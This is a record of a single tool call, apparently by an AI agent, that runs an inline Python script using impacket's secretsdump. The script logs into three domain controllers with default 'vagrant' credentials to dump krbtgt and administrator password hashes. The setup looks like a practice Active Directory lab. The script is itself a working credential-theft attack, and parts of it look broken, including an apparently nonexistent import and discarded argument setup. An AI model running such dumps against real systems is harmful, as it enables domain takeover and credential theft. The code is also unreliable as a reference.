# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~60s, secretsdump vagrant@3 DCs for krbtgt+admin hashes","directly_call_identifier":"secretsdump_three_dc_vagrant","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"set +e\npython3 - \u003c\u003c'PY'\nimport sys, io, re, hashlib\nsys.path.insert(0, '/home/djx/.local/lib/python3.8/site-packages')\n\n# impacket 0.13.1 secretsdump - 已确认 secretsdump.py 可用\nimport importlib.util\nspec = importlib.util.spec_from_file_location('secretsdump', '/home/djx/.local/lib/python3.8/site-packages/impacket/examples/secretsdump.py')\nmod = importlib.util.module_from_spec(spec)\nspec.loader.exec_module(mod)\n\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.impacket_smbconnection import SMBConnection as SMB2\n\nnt = hashlib.new('md4', 'vagrant'.encode('utf-16-le')).digest()\nprint('vagrant NT-hash:', nt.hex(), flush=True)\n\n# 走 secretsdump - 用 vagrant:vagrant 走 DC\n# secretsdump 主入口: class DumpSecrets\n# 但 examples 入口用命令行 parseArgs; 我们直接构造最简调用\n\nimport argparse\nsys.argv = ['secretsdump.py', 'vagrant:vagrant@192.168.56.10', '-just-dc-user', 'krbtgt']\ntry:\n    sys.argv = ['secretsdump.py', '-k', '-no-pass', '-target-ip', '192.168.56.12', '-just-dc-user', 'krbtgt', 'ESSOS.LOCAL/vagrant@meereen.essos.local']\nexcept Exception:\n    pass\n\n# 改用 SMBConnection + secretsdump 内部方法直接调用\n# 看 secretsdump.py 源码: DumpSecrets 主类\n# 直接实例化 + 跑远程\nfor ip, domain in [('192.168.56.10', 'SEVENKINGDOMS'), ('192.168.56.11', 'NORTH'), ('192.168.56.12', 'ESSOS')]:\n    print(f'\\n========== secretsdump vagrant@{ip} ({domain}) ==========', flush=True)\n    try:\n        c = SMBConnection(ip, ip, sess_port=445, timeout=10)\n        c.login('vagrant', 'vagrant', domain=domain)\n        print('  SMB login OK with plaintext vagrant:vagrant', flush=True)\n        # 实例化 DumpSecrets\n        dumper = mod.DumpSecrets('vagrant', 'vagrant', domain, c, False, False)\n        dumper.dump()  # 会远程执行所有 secretsdump 操作\n        c.logoff()\n    except Exception as e:\n        print(f'  ERR: {type(e).__name__}: {e}', flush=True)\nPY\n","timeout":90}}
```

